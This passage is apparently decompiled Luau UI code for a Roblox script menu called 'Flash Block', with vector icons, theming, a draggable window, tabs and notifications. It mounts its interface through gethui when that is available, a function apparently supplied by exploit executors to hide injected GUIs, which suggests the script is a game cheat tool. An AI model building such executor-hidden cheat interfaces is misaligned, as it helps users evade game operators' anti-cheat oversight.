		crown = {Lines = {{
			2,
			18,
			3.5,
			7,
			8.5,
			11.5,
			12,
			4,
			15.5,
			11.5,
			20.5,
			7,
			22,
			18,
			2,
			18,
		}, {5, 21, 19, 21}}},
		["map-pin"] = {Curves = {{
			12,
			10,
			8,
			180,
			360,
		}}, Lines = {{
			4,
			10,
			12,
			22,
			20,
			10,
		}}, Circles = {{12, 10, 3}}},
		["trending-up"] = {Lines = {{
			22,
			7,
			13.5,
			15.5,
			8.5,
			10.5,
			2,
			17,
		}, {
			16,
			7,
			22,
			7,
			22,
			13,
		}}},
		["dollar-sign"] = {Lines = {{12, 2, 12, 22}, {17, 5, 9.5, 5}, {9.5, 12, 14.5, 12}, {14.5, 19, 6, 19}}, Curves = {{
			9.5,
			8.5,
			3.5,
			90,
			270,
		}, {
			14.5,
			15.5,
			3.5,
			-90,
			90,
		}}},
		["chevron-down"] = {Lines = {{
			6,
			9,
			12,
			15,
			18,
			9,
		}}},
		target = {Circles = {{12, 12, 10}, {12, 12, 6}, {12, 12, 2}}},
		["log-out"] = {Lines = {{
			9,
			21,
			4,
			21,
			4,
			3,
			9,
			3,
		}, {
			16,
			17,
			21,
			12,
			16,
			7,
		}, {21, 12, 9, 12}}},
		layers = {Lines = {{
			12,
			2,
			2,
			7,
			12,
			12,
			22,
			7,
			12,
			2,
		}, {
			2,
			17,
			12,
			22,
			22,
			17,
		}, {
			2,
			12,
			12,
			17,
			22,
			12,
		}}},
		["corner-up-left"] = {Lines = {{
			9,
			14,
			4,
			9,
			9,
			4,
		}, {
			20,
			20,
			20,
			13,
			18.8,
			10.2,
			16,
			9,
			4,
			9,
		}}},
	}}
	ui.icons = tbl12
	ui.icons.Draw = function(arg25, dots, maxVal, arg26)
		local list16 = {}
		local v55 = ui.icons
		local v56, target2 = v55.Shapes[dots]
		if v56 then
			target2 = v56
		else
			dots = ui.icons
			target2 = dots.Shapes.target
		end
		v55 = maxVal / 24
		local maxVal2 = math.max(1.5, 2 * v55)
		list16[21] = maxVal2
		local v57
		list16[24] = v57
		if type(arg26) == "string" then
			v56 = ui.theme
			dots = v56[arg26]
			list16[24] = dots
		else
			list16[24] = arg26
		end
		dots = ui.create
		local v58 = dots("Frame", {Size = UDim2.fromOffset(maxVal, maxVal), BackgroundTransparency = 1}, arg25)
		list16[22] = v58
		local tbl13 = {Root = list16[22], Fills = {}, Strokes = {}}
		list16[25] = tbl13
		local function v59(arg27, arg28, arg29, arg30)
			local v60, tbl14, v61, v62 = ui.create, {AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset((arg27 + arg29) / 2, (arg28 + arg30) / 2)}
			v61, v62, tbl14.Size = list16[21], list16[21], UDim2.fromOffset(math.sqrt(((arg29 - arg27) ^ 2) + ((arg30 - arg28) ^ 2)) + list16[21], list16[21])
			tbl14.Rotation = math.deg(math.atan2(arg30 - arg28, arg29 - arg27))
			arg28 = list16[24]
			tbl14.BackgroundColor3 = arg28
			tbl14.BorderSizePixel = 0
			arg30 = list16[22]
			arg27, v61, arg28 = v60("Frame", tbl14, arg30), ui.addCorner, list16[21]
			v61(arg27, arg28 / 2)
			v60, arg28 = list16[25]
			arg28, v60.Fills[#list16[25].Fills + 1] = list16[25], arg27
		end
		arg25 = function(x, y, width, height, radius)
			local shape = ui.create("Frame", {
				Position = UDim2.fromOffset(x, y),
				Size = UDim2.fromOffset(width, height),
				BackgroundTransparency = 1,
				BorderSizePixel = 0,
			}, list16[22])
			ui.addCorner(shape, radius)
			local stroke = ui.create("UIStroke", {Thickness = list16[21], Color = list16[24]}, shape)
			table.insert(list16[25].Strokes, stroke)
		end
		for key12, item12 in target2.Lines or {} do
			for i4 = 1, #item12 - 3, 2 do
				v59(item12[i4] * v55, item12[i4 + 1] * v55, item12[i4 + 2] * v55, item12[i4 + 3] * v55)
			end
		end
		for key13, item13 in target2.Curves or {} do
			maxVal = math.max(4, math.ceil(math.abs(item13[5] - item13[4]) / 18))
			v56, dots = nil
			for i5 = 0, maxVal, 1 do
				key13 = math.rad(item13[4] + (((item13[5] - item13[4]) * i5) / maxVal))
				local v63, v64 = (item13[1] + (item13[3] * math.cos(key13))) * v55, (item13[2] + (item13[3] * math.sin(key13))) * v55
				if v56 then
					v59(v56, dots, v63, v64)
				end
				v56, dots = v63, v64
			end
		end
		for key14, item14 in target2.Circles or {} do
			arg25((item14[1] - item14[3]) * v55, (item14[2] - item14[3]) * v55, (item14[3] * 2) * v55, (item14[3] * 2) * v55, 999)
		end
		for key15, item15 in target2.Rects or {} do
			arg25(item15[1] * v55, item15[2] * v55, item15[3] * v55, item15[4] * v55, item15[5] * v55)
		end
		dots = target2.Dots or {}
		for key16, item16 in dots do
			key16 = ui.create
			v59, target2 = key16("Frame", {
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.fromOffset(item16[1] * v55, item16[2] * v55),
				Size = UDim2.fromOffset((item16[3] * 2) * v55, (item16[3] * 2) * v55),
				BackgroundColor3 = list16[24],
				BorderSizePixel = 0,
			}, list16[22]), ui.addCorner
			target2(v59, 999)
			list16[25].Fills[#list16[25].Fills + 1] = v59
		end
		if type(arg26) == "string" then
			v56, v59 = ui.themer
			v59, v56.Icons[#ui.themer.Icons + 1] = ui.themer, {list16[25], arg26}
		end
		return list16[25]
	end
	ui.icons.Paint = function(arg31, arg32, arg33)
		local fills = arg31.Fills
		for key17, item17 in fills do
			if arg33 then
				if arg33 > 0 then
					key17 = ui.tween
					key17(item17, {BackgroundColor3 = arg32}, arg33)
				else
					item17.BackgroundColor3 = arg32
				end
			else
				item17.BackgroundColor3 = arg32
			end
		end
		fills = arg31.Strokes
		for key18, item18 in fills do
			if arg33 then
				if arg33 > 0 then
					key18 = ui.tween
					key18(item18, {Color = arg32}, arg33)
				else
					item18.Color = arg32
				end
			else
				item18.Color = arg32
			end
		end
	end
	ui.themer.Paint = function(arg34, arg35)
		local v65 = ui.themer
		local binds = v65.Binds
		for key19, item19 in binds do
			local inst6, v66, v67 = item19[1], item19[2], item19[3]
			item19 = inst6.Parent and ((if arg35 then v67 == "Accent" else not arg35) or (v67 == "Accent2"))
			if item19 then
				if arg34 then
					v65 = ui.theme
					inst6[v66] = v65[v67]
				else
					local v68, list17, v69 = ui.tween, {}, ui.theme
					list17[v66] = v69[v67]
					v68(inst6, list17, 0.35)
				end
			end
		end
		v65 = ui.themer
		binds = v65.Grads
		for key20, item20 in binds do
			if item20[1].Parent then
				v65, key20 = nil
				v65, key20, item20[1].Color = ui.theme, ui.theme, ColorSequence.new(ui.theme[item20[2]], ui.theme[item20[3]])
			end
		end
		v65 = ui.themer
		binds = v65.Icons
		for key21, item21 in binds do
			if (if arg35 then item21[2] == "Accent" else not arg35) or (item21[2] == "Accent2") then
				v65 = ui.icons
				local paint, v70, v71, v72, v73 = v65.Paint, item21[1], ui.theme, ui.theme[item21[2]], if arg34 then 0 else 0.35
				paint(v70, v72, v73)
			end
		end
		binds = ui.themer
		local v74, v75 = binds.Ink(), ui.themer
		binds = v75.Inks
		for key22, item22 in binds do
			if type(item22) == "table" then
				v65 = ui.icons
				v65.Paint(item22, v74)
			else
				item22.TextColor3 = v74
			end
		end
		if not (arg35) then
			v65 = ui.themer
			for key23, item23 in v65.Hooks do
				pcall(item23, arg34)
			end
		end
		arg35 = ui.theme
		S.Skin.Theme = arg35
		S.Skin.Version = S.Skin.Version + 1
	end
	ui.themer.Apply = function(arg36, arg37)
		local aurora = list15[arg36] or list15.Aurora
		for key24, item24 in aurora do
			arg36 = ui.theme
			arg36[key24] = item24
		end
		arg36 = ui.themer
		arg36.Paint(arg37)
	end
	playerGui = nil
	if type(gethui) == "function" then
		wait, v18 = pcall(gethui)
		playerGui = if wait then if typeof(v18) == "Instance" then v18 else playerGui else playerGui
	else
	end
	playerGui = (playerGui or LocalPlayer:FindFirstChildOfClass("PlayerGui")) or LocalPlayer:WaitForChild("PlayerGui")
	local v76 = ui.create("ScreenGui", {
		Name = "FlashBlock",
		ResetOnSpawn = false,
		IgnoreGuiInset = true,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
		DisplayOrder = 120,
	}, playerGui)
	ui.screenGui = v76
	S.ScreenGui = ui.screenGui
	local clamped = math.clamp(tonumber(ui.config.Width) or 640, 560, 1100)
	ui.windowWidth = clamped
	local clamped2, v77, tbl15, tbl16, list18 = math.clamp(tonumber(ui.config.Height) or 440, 380, 800), 172, {Pages = {}, Tabs = {}, Tab = "Targets", Rows = {}}, {Cards = {}, Drag = nil}, {}
	ui.windowHeight = clamped2
	ui.sidebarWidth = v77
	ui.nav = tbl15
	ui.cards = tbl16
	ui.glassFrames = list18
	local v78 = function(frame)
		frame.BackgroundTransparency = math.clamp(tonumber(ui.config.Transparency) or 0, 0, 90) / 100
		table.insert(ui.glassFrames, frame)
	end
	list5.Transparency = function(arg38)
		local v79, v80 = math.clamp(tonumber(arg38) or 0, 0, 90) / 100, ui.glassFrames
		for key25, item25 in v80 do
			item25.BackgroundTransparency = v79
		end
		S.Skin.Alpha = v79
		S.Skin.Version = S.Skin.Version + 1
	end
	local list19 = {}
	ui.smoothMoves = list19
	ui.connect(RunService.RenderStepped, function(arg39)
		local v81, v82 = 1 - math.exp(-16 * arg39), ui.smoothMoves
		for key26, item26 in v82 do
			if not (key26.Parent) then
				arg39 = ui.smoothMoves
				arg39[key26] = nil
				continue
			end
			local lerp = key26.Position:Lerp(item26, v81)
			if math.abs(lerp.X.Offset - item26.X.Offset) < 0.3 then
				if math.abs(lerp.Y.Offset - item26.Y.Offset) < 0.3 then
					key26.Position = item26
					local v83 = ui.smoothMoves
					v83[key26] = nil
				else
					key26.Position = lerp
				end
			else
				key26.Position = lerp
			end
		end
	end)
	ui.cards.Hook = function(entry, header)
		ui.cards.Cards[entry.Title] = entry
		ui.connect(header.InputBegan, function(input)
			if ui.cards.Drag or not ui.makeDraggable(input) then
				return
			end
			local start = entry.Box.AbsolutePosition - ui.screenGui.AbsolutePosition
			ui.smoothMoves[entry.Box] = nil
			ui.cards.Drag = {Input = input, From = input.Position, Start = start, Entry = entry, Moved = false}
		end)
	end
	local v84 = ui.create("CanvasGroup", {
		Size = UDim2.fromOffset(ui.windowWidth + 48, ui.windowHeight + 48),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		GroupTransparency = 0,
	}, ui.screenGui)
	ui.windowGroup = v84
	local v85 = ui.create("Frame", {
		Size = UDim2.fromOffset(ui.windowWidth, ui.windowHeight),
		Position = UDim2.fromOffset(24, 24),
		BorderSizePixel = 0,
		Active = true,
		BackgroundColor3 = Color3.new(1, 1, 1),
	}, ui.windowGroup)
	ui.window = v85
	v78(ui.window)
	local v86 = ui.create("UIGradient", {}, ui.window)
	ui.backGradient = v86
	local v87 = function()
		local split = math.clamp(ui.sidebarWidth / ui.windowWidth, 0.01, 0.98)
		ui.backGradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, ui.theme.Panel),
			ColorSequenceKeypoint.new(split, ui.theme.Panel),
			ColorSequenceKeypoint.new(split + 0.002, ui.theme.Back),
			ColorSequenceKeypoint.new(1, ui.theme.Back),
		})
	end
	ui.paintBack = v87
	ui.paintBack()
	table.insert(ui.themer.Hooks, ui.paintBack)
	ui.addCorner(ui.window, 14)
	v18 = ui.create("UIStroke", {Thickness = 1.5, Color = Color3.new(1, 1, 1), Transparency = 0.25, ApplyStrokeMode = Enum.ApplyStrokeMode.Border}, ui.window)
	local v88 = ui.addStroke(v18, 35)
	local v89 = ui.create("UIScale", {Scale = 1}, ui.windowGroup)
	ui.windowScale = v89
	ui.nav.Base = 1
	ui.updateScale = function()
		local currentCamera = Workspace.CurrentCamera
		local viewportSize = (currentCamera and currentCamera.ViewportSize) or Vector2.new(1280, 720)
		local clamped3, cards, v90 = math.clamp(math.min(viewportSize.X / 680, viewportSize.Y / 480), 0.55, 1), ui.nav
		v90, cards.Base = ui.config, (clamped3 * math.clamp(tonumber(ui.config.Scale) or 100, 50, 150)) / 100
		currentCamera, v90 = ui.windowScale, ui.nav
		currentCamera.Scale = v90.Base
		v90 = ui.cards
		cards = v90.Cards
		for key27, item27 in cards do
			if item27.Scale then
				key27 = nil
				key27, item27.Scale.Scale = ui.nav, ui.nav.Base
			end
		end
	end
	list5.Scale = function()
		ui.updateScale()
	end
	ui.updateScale()
	if Workspace.CurrentCamera then
		ui.connect(Workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"), ui.updateScale)
	end
	wait = ui.create("Frame", {Size = UDim2.new(0, ui.sidebarWidth, 1, 0), BackgroundTransparency = 1, BorderSizePixel = 0}, ui.window)
	v18 = ui.create("Frame", {Size = UDim2.new(1, 0, 0, 64), BackgroundTransparency = 1, Active = true}, wait)
	playerGui = ui.create("Frame", {Size = UDim2.fromOffset(36, 36), Position = UDim2.fromOffset(16, 14), BorderSizePixel = 0}, v18)
	ui.bindTheme(playerGui, "BackgroundColor3", "Field")
	ui.addCorner(playerGui, 10)
	v78(playerGui)
	ui.addStroke(ui.create("UIStroke", {Thickness = 1.5, Color = Color3.new(1, 1, 1), ApplyStrokeMode = Enum.ApplyStrokeMode.Border}, playerGui), 45)
	ui.create("ImageLabel", {
		Size = UDim2.fromOffset(30, 30),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		BackgroundTransparency = 1,
		Image = v5,
	}, playerGui)
	ui.addRowLabel(v18, {
		Text = "Flash Block",
		FontFace = ui.fonts.Bold,
		TextSize = 16,
		Size = UDim2.new(1, -66, 0, 18),
		Position = UDim2.fromOffset(60, 23),
	})
	local v91 = ui.create("Frame", {Size = UDim2.new(1, -20, 0, 200), Position = UDim2.fromOffset(10, 76), BackgroundTransparency = 1}, wait)
	ui.create("UIListLayout", {Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder}, v91)
	playerGui = Workspace:FindFirstChild("AuroraFlashDebugPaths")
	if playerGui then
		playerGui:Destroy()
	end
	local v92 = ui.create("Frame", {Size = UDim2.new(1, -172, 0, 60), Position = UDim2.fromOffset(ui.sidebarWidth, 0), BackgroundTransparency = 1, Active = true}, ui.window)
	local label = ui.addRowLabel(v92, {
		Text = "Targets",
		FontFace = ui.fonts.Bold,
		TextSize = 18,
		Size = UDim2.new(1, -110, 0, 22),
		Position = UDim2.fromOffset(18, 19),
	})
	local function draw(tbl17, arg40)
		local list20 = {}
		local v93 = ui.create
		local v94, v95 = v93("TextButton", {
			Size = UDim2.fromOffset(28, 28),
			Position = UDim2.new(1, tbl17, 0, 16),
			AutoButtonColor = false,
			Text = "",
			BorderSizePixel = 0,
		}, v92), ui.bindTheme
		list20[37] = v94
		v95(list20[37], "BackgroundColor3", "Field")
		v93 = ui.addCorner
		v93(list20[37], 8)
		local list21, tbl18 = {}, {45, -45}
		for key28, item28 in tbl18 do
			v95, tbl17, key28 = ui.create, {
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.fromScale(0.5, 0.5),
				Size = UDim2.fromOffset(13, 2),
				Rotation = item28,
				BorderSizePixel = 0,
			}, ui.theme
			tbl17.BackgroundColor3 = key28.Sub
			item28, v93 = v95("Frame", tbl17, list20[37]), ui.addCorner
			v93(item28, 1)
			list21[#list21 + 1] = item28
		end
		list20[38] = function(arg41)
			for key29, item29 in list21 do
				key29 = ui.tween
				key29(item29, {BackgroundColor3 = arg41}, 0.15)
			end
		end
		table.insert(ui.themer.Hooks, function()
			for key30, item30 in list21 do
				key30 = ui.theme
				item30.BackgroundColor3 = key30.Sub
			end
		end)
		v93 = ui.connect
		v93(list20[37].MouseEnter, function()
			ui.tween(list20[37], {BackgroundColor3 = ui.theme.FieldHover}, 0.15)
			list20[38](ui.theme.Text)
		end)
		tbl17 = ui.connect
		tbl17(list20[37].MouseLeave, function()
			ui.tween(list20[37], {BackgroundColor3 = ui.theme.Field}, 0.15)
			list20[38](ui.theme.Sub)
		end)
		v95 = ui.connect
		v95(list20[37].MouseButton1Click, arg40)
		return list20[37]
	end
	local v96 = ui.create("Frame", {Size = UDim2.new(1, -204, 1, -76), Position = UDim2.fromOffset(188, 62), BackgroundTransparency = 1}, ui.window)
	local v97 = function(open)
		ui.state.Open = open
		local group, base = ui.windowGroup, ui.nav.Base
		if open then
			group.Visible = true
			ui.windowScale.Scale = base * 0.94
			ui.tween(ui.windowScale, {Scale = base}, 0.25)
			ui.tween(group, {GroupTransparency = 0}, 0.2)
		else
			ui.tween(ui.windowScale, {Scale = base * 0.94}, 0.18)
			ui.tween(group, {GroupTransparency = 1}, 0.18)
			task.delay(0.19, function()
				if not ui.state.Open then
					group.Visible = false
				end
			end)
		end
	end
	ui.toggleMenu = v97
	playerGui = function(handle, target, onClick)
		local active, from, start, moved
		ui.connect(handle.InputBegan, function(input)
			if active or not ui.makeDraggable(input) then
				return
			end
			active, from, start, moved = input, input.Position, target.Position, false
		end)
		ui.connect(ui.UserInputService.InputChanged, function(input)
			if not active or (input.UserInputType ~= Enum.UserInputType.MouseMovement and input ~= active) then
				return
			end
			local move = input.Position - from
			if move.Magnitude > 4 then
				moved = true
			end
			if moved then
				ui.smoothMoves[target] = UDim2.new(start.X.Scale, start.X.Offset + move.X, start.Y.Scale, start.Y.Offset + move.Y)
			end
		end)
		ui.connect(ui.UserInputService.InputEnded, function(input)
			if not active or (input ~= active and input.UserInputType ~= Enum.UserInputType.MouseButton1) then
				return
			end
			active = nil
			if not moved and onClick then
				onClick()
			end
		end)
	end
	playerGui(v92, ui.windowGroup)
	playerGui(v18, ui.windowGroup)
	draw(-42, function()
		ui.toggleMenu(false)
	end)
	local v98 = function(width, height)
		ui.windowWidth = math.floor(math.clamp(tonumber(width) or 640, 560, 1100))
		ui.windowHeight = math.floor(math.clamp(tonumber(height) or 440, 380, 800))
		ui.window.Size = UDim2.fromOffset(ui.windowWidth, ui.windowHeight)
		ui.windowGroup.Size = UDim2.fromOffset(ui.windowWidth + 48, ui.windowHeight + 48)
		ui.paintBack()
	end
	ui.resizeWindow = v98
	list5.Width = function(value)
		ui.resizeWindow(value, ui.windowHeight)
	end
	list5.Height = function(value)
		ui.resizeWindow(ui.windowWidth, value)
	end
	draw, wait = ui.create("TextButton", {
		Size = UDim2.fromOffset(18, 18),
		AnchorPoint = Vector2.new(1, 1),
		Position = UDim2.new(1, -4, 1, -4),
		BackgroundTransparency = 1,
		AutoButtonColor = false,
		Text = "",
		ZIndex = 20,
	}, ui.window), {11, 6}
	for key31, item31 in wait do
		local tbl19, fromOffset, v99, v100 = {
			Size = UDim2.fromOffset(item31, 2),
			AnchorPoint = Vector2.new(0.5, 0.5),
			Rotation = -45,
			BorderSizePixel = 0,
			ZIndex = 20,
		}, UDim2.fromOffset, if key31 == 1 then 10 else 13, if key31 == 1 then 10 else 13
		tbl19.Position = fromOffset(v99, v100)
		item31 = ui.create("Frame", tbl19, draw)
		ui.addCorner(item31, 1)
		ui.bindTheme(item31, "BackgroundColor3", "Faint")
	end
	local v101
	ui.resizing = v101
	ui.connect(draw.InputBegan, function(input)
		if ui.resizing or not ui.makeDraggable(input) then
			return
		end
		ui.smoothMoves[ui.windowGroup] = nil
		ui.resizing = {Input = input, From = input.Position, W = ui.windowWidth, H = ui.windowHeight, Pos = ui.windowGroup.Position}
	end)
	ui.connect(ui.UserInputService.InputChanged, function(input)
		if not ui.resizing then
			return
		end
		if input.UserInputType ~= Enum.UserInputType.MouseMovement then
			if input ~= ui.resizing.Input then
				return
			end
		end
		local v102, part, v103 = ui.nav, (input.Position - ui.resizing.From) / ui.nav.Base, ui.resizeWindow
		v103(ui.resizing.W + part.X, ui.resizing.H + part.Y)
		v103, input, part = ui.nav, (Vector2.new(ui.windowWidth - ui.resizing.W, ui.windowHeight - ui.resizing.H) * ui.nav.Base) / 2, ui.windowGroup
		part.Position = ui.resizing.Pos + UDim2.fromOffset(input.X, input.Y)
	end)
	ui.connect(ui.UserInputService.InputEnded, function(input2)
		local v104 = ui.resizing and ((input2 == ui.resizing.Input) or (input2.UserInputType == Enum.UserInputType.MouseButton1))
		if v104 then
			ui.resizing = nil
			local v105, v106 = ui.config, ui.config
			v105.Width, v106.Height = ui.windowWidth, ui.windowHeight
			v106 = ui.saveConfig
			v106()
		end
	end)
	draw = ui.create("TextButton", {
		Size = UDim2.fromOffset(46, 46),
		Position = UDim2.new(0, 18, 0.35, 0),
		AutoButtonColor = false,
		Text = "",
		BorderSizePixel = 0,
	}, ui.screenGui)
	ui.bindTheme(draw, "BackgroundColor3", "Card")
	ui.addCorner(draw, 12)
	v78(draw)
	ui.addStroke(ui.create("UIStroke", {Thickness = 1.5, Color = Color3.new(1, 1, 1), ApplyStrokeMode = Enum.ApplyStrokeMode.Border}, draw), 45)
	ui.create("ImageLabel", {
		Size = UDim2.fromOffset(36, 36),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		BackgroundTransparency = 1,
		Image = v5,
	}, draw)
	playerGui(draw, draw, function()
		ui.toggleMenu(not ui.state.Open)
	end)
	local v107 = ui.create("Frame", {AnchorPoint = Vector2.new(1, 1), Position = UDim2.new(1, -18, 1, -18), Size = UDim2.fromOffset(300, 300), BackgroundTransparency = 1}, ui.screenGui)
	ui.create("UIListLayout", {Padding = UDim.new(0, 6), VerticalAlignment = Enum.VerticalAlignment.Bottom, HorizontalAlignment = Enum.HorizontalAlignment.Right, SortOrder = Enum.SortOrder.LayoutOrder}, v107)
	local v108 = 0
	ui.refreshTargets = function(arg42, label2)
		local list22 = {}
		S.Log("Notify", arg42)
		local inst7 = ui.screenGui
		if not (inst7.Parent) then
			return
		end
		v108 += 1
		local v109, list23, tbl20, tbl21 = if label2 == "Good" then "Good" else if label2 == "Bad" then "Bad" else "Accent", ui.create, {Size = UDim2.fromOffset(290, 42)}, ui.theme
		tbl20.BackgroundColor3 = tbl21.Card
		tbl20.BorderSizePixel = 0
		tbl20.LayoutOrder = v108
		tbl20.BackgroundTransparency = 1
		local v110, v111 = list23("Frame", tbl20, v107), ui.addCorner
		list22[49] = v110
		v111(list22[49], 10)
		inst7, list23, v111 = ui.create, {}, ui.theme
		list23.Color = v111.Line
		list23.Transparency = 1
		local v112, tbl22 = inst7("UIStroke", list23, list22[49]), ui.create
		list22[50] = v112
		tbl21, tbl20 = {Size = UDim2.new(0, 3, 1, -16), Position = UDim2.fromOffset(8, 8)}, ui.theme
		tbl21.BackgroundColor3 = tbl20[v109]
		tbl21.BorderSizePixel = 0
		tbl21.BackgroundTransparency = 1
		local v113, v114 = tbl22("Frame", tbl21, list22[49]), ui.addCorner
		list22[51] = v113
		v114(list22[51], 2)
		tbl20 = ui.icons
		list23, inst7, v111 = tbl20.Draw, if label2 == "Good" then "check" else if label2 == "Bad" then "x" else "sparkles", ui.theme
		local v115 = list23(list22[49], inst7, 16, ui.theme[v109])
		list22[53] = v115
		list22[53].Root.Position = UDim2.fromOffset(20, 14)
		list23, tbl22, inst7 = ui.create, {BackgroundTransparency = 1, Size = UDim2.new(1, -54, 1, 0), Position = UDim2.fromOffset(44, 0)}, ui.fonts
		tbl22.FontFace = inst7.Semi
		tbl22.TextSize = 12
		label2 = ui.theme
		tbl22.TextColor3 = label2.Text
		tbl22.TextTransparency = 1
		tbl22.TextXAlignment = Enum.TextXAlignment.Left
		tbl22.TextWrapped = true
		tbl22.Text = arg42
		local v116, v117 = list23("TextLabel", tbl22, list22[49]), ui.tween
		list22[52] = v116
		v117(list22[49], {BackgroundTransparency = 0.05}, 0.25)
		tbl20 = ui.tween
		tbl20(list22[50], {Transparency = 0}, 0.25)
		v114 = ui.tween
		v114(list22[51], {BackgroundTransparency = 0}, 0.25)
		tbl22 = ui.tween
		tbl22(list22[52], {TextTransparency = 0}, 0.25)
		task.delay(3.2, function()
			if not list22[49].Parent then
				return
			end
			ui.tween(list22[49], {BackgroundTransparency = 1}, 0.3)
			ui.tween(list22[50], {Transparency = 1}, 0.3)
			ui.tween(list22[51], {BackgroundTransparency = 1}, 0.3)
			ui.tween(list22[52], {TextTransparency = 1}, 0.3)
			for _, fill in list22[53].Fills do
				ui.tween(fill, {BackgroundTransparency = 1}, 0.3)
			end
			for _, stroke in list22[53].Strokes do
				ui.tween(stroke, {Transparency = 1}, 0.3)
			end
			task.wait(0.32)
			list22[49]:Destroy()
		end)
	end
	ui.openTab = function(arg43)
		local v118 = ui.nav
		v118.Tab = arg43
		label.Text = arg43
		v118 = ui.nav
		local pages = v118.Pages
		for key32, item32 in pages do
			v118 = key32 == arg43
			if v118 then
				if not (item32.Visible) then
					item32.Position = UDim2.fromOffset(0, 12)
					key32 = ui.tween
					key32(item32, {Position = UDim2.new()}, 0.28)
				end
			end
			item32.Visible = v118
		end
		v118 = ui.nav
		pages = v118.Tabs
		for key33, item33 in pages do
			local v119, paint2 = key33 == arg43, ui.tween
			local button, list24, v120 = item33.Button, {}, if v119 then 0 else 1
			list24.BackgroundTransparency = v120
			paint2(button, list24, 0.2)
			key33 = nil
			key33, item33.Button.BackgroundColor3 = ui.theme, ui.theme.Field
			item33.Bar.Visible = v119
			v118 = ui.icons
			paint2, key33, button = v118.Paint, item33.Glyph
			if v119 then
				list24 = ui.theme
				button = list24.Accent
			else
				local v121 = ui.theme
				button = v121.Faint
			end
			paint2(key33, button, 0.2)
			list24, paint2 = item33.Text
			if v119 then
				item33 = ui.theme
				paint2 = item33.Text
			else
				button = ui.theme
				paint2 = button.Sub
			end
			list24.TextColor3 = paint2
		end
	end
	table.insert(ui.themer.Hooks, function()
		ui.openTab(ui.nav.Tab)
	end)
	local function v122(arg44, tbl23, draw2)
		local list25 = {}
		list25[55] = arg44
		local v123, tbl24, v124 = ui.create, {
			Size = UDim2.new(1, 0, 0, 36),
			AutoButtonColor = false,
			Text = "",
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
		}, ui.theme
		tbl24.BackgroundColor3 = v124.Field
		tbl24.LayoutOrder = draw2
		local v125, v126 = v123("TextButton", tbl24, v91), ui.addCorner
		list25[56] = v125
		v126(list25[56], 9)
		v126 = ui.create
		tbl24, draw2 = v126("Frame", {
			Size = UDim2.fromOffset(3, 18),
			Position = UDim2.fromOffset(0, 9),
			BackgroundColor3 = Color3.new(1, 1, 1),
			BorderSizePixel = 0,
			Visible = false,
		}, list25[56]), ui.addCorner
		draw2(tbl24, 2)
		draw2 = ui.addStroke
		draw2(tbl24, 90)
		v123 = ui.icons
		v126, draw2 = ui.theme, v123.Draw(list25[56], tbl23, 16, ui.theme.Faint)
		draw2.Root.Position = UDim2.fromOffset(12, 11)
		v124, tbl23, v123 = ui.create, {BackgroundTransparency = 1, Size = UDim2.new(1, -44, 1, 0), Position = UDim2.fromOffset(38, 0)}, ui.fonts
		tbl23.FontFace = v123.Semi
		tbl23.TextSize = 13
		v123 = ui.theme
		tbl23.TextColor3 = v123.Sub
		tbl23.TextXAlignment = Enum.TextXAlignment.Left
		tbl23.Text = list25[55]
		local v127, v128 = v124("TextLabel", tbl23, list25[56]), ui.nav
		v128.Tabs[list25[55]] = {Button = list25[56], Bar = tbl24, Glyph = draw2, Text = v127}
		tbl24 = ui.connect
		tbl24(list25[56].MouseEnter, function()
			if ui.nav.Tab ~= list25[55] then
				ui.tween(list25[56], {BackgroundTransparency = 0.5}, 0.15)
			end
		end)
		tbl24 = ui.connect
		tbl24(list25[56].MouseLeave, function()
			if ui.nav.Tab ~= list25[55] then
				ui.tween(list25[56], {BackgroundTransparency = 1}, 0.15)
			end
		end)
		v123 = ui.connect
		v123(list25[56].MouseButton1Click, function()
			ui.openTab(list25[55])
		end)
		v123 = ui.create
		draw2, v124 = v123("Frame", {Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Visible = false}, v96), ui.nav
		v124.Pages[list25[55]] = draw2
		return draw2
	end
	wait = function(page)
		local scroll = ui.create("ScrollingFrame", {
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			ScrollBarThickness = 3,
			CanvasSize = UDim2.new(),
			AutomaticCanvasSize = Enum.AutomaticSize.Y,
		}, page)
		ui.bindTheme(scroll, "ScrollBarImageColor3", "Accent")
		ui.create("UIListLayout", {Padding = UDim.new(0, 10), SortOrder = Enum.SortOrder.LayoutOrder}, scroll)
		ui.create("UIPadding", {PaddingRight = UDim.new(0, 8), PaddingTop = UDim.new(0, 2), PaddingLeft = UDim.new(0, 2), PaddingBottom = UDim.new(0, 2)}, scroll)
		return scroll
	end
	ui.cards.Float = function(entry, x, y, width)
		if entry.Floating then
			return
		end
		local box = entry.Box
		width = math.clamp(width or box.AbsoluteSize.X / ui.nav.Base, 200, 900)
		entry.Floating = true
		box.Parent = ui.screenGui
		box.Size = UDim2.fromOffset(width, 0)
		box.Position = UDim2.fromOffset(x, y)
		entry.Width = width
		entry.Scale = ui.create("UIScale", {Scale = ui.nav.Base * 0.96}, box)
		ui.tween(entry.Scale, {Scale = ui.nav.Base}, 0.2)
		entry.Pin.Visible = true
	end
	ui.cards.Home = function(entry, animate)
		if not entry.Floating then
			return
		end
		local box = entry.Box
		entry.Floating = false
		ui.smoothMoves[box] = nil
		if entry.Scale then
			entry.Scale:Destroy()
			entry.Scale = nil
		end
		entry.Pin.Visible = false
		box.Parent = entry.Home
		box.Size = UDim2.new(1, 0, 0, 0)
		box.Position = UDim2.new()
		if animate then
			local scale = ui.create("UIScale", {Scale = 0.96}, box)
			ui.tween(scale, {Scale = 1}, 0.2)
			task.delay(0.22, scale.Destroy, scale)
		end
	end
	ui.cards.Remember = function(entry)
		local saved = table.clone(ui.config.Floating)
		if entry.Floating then
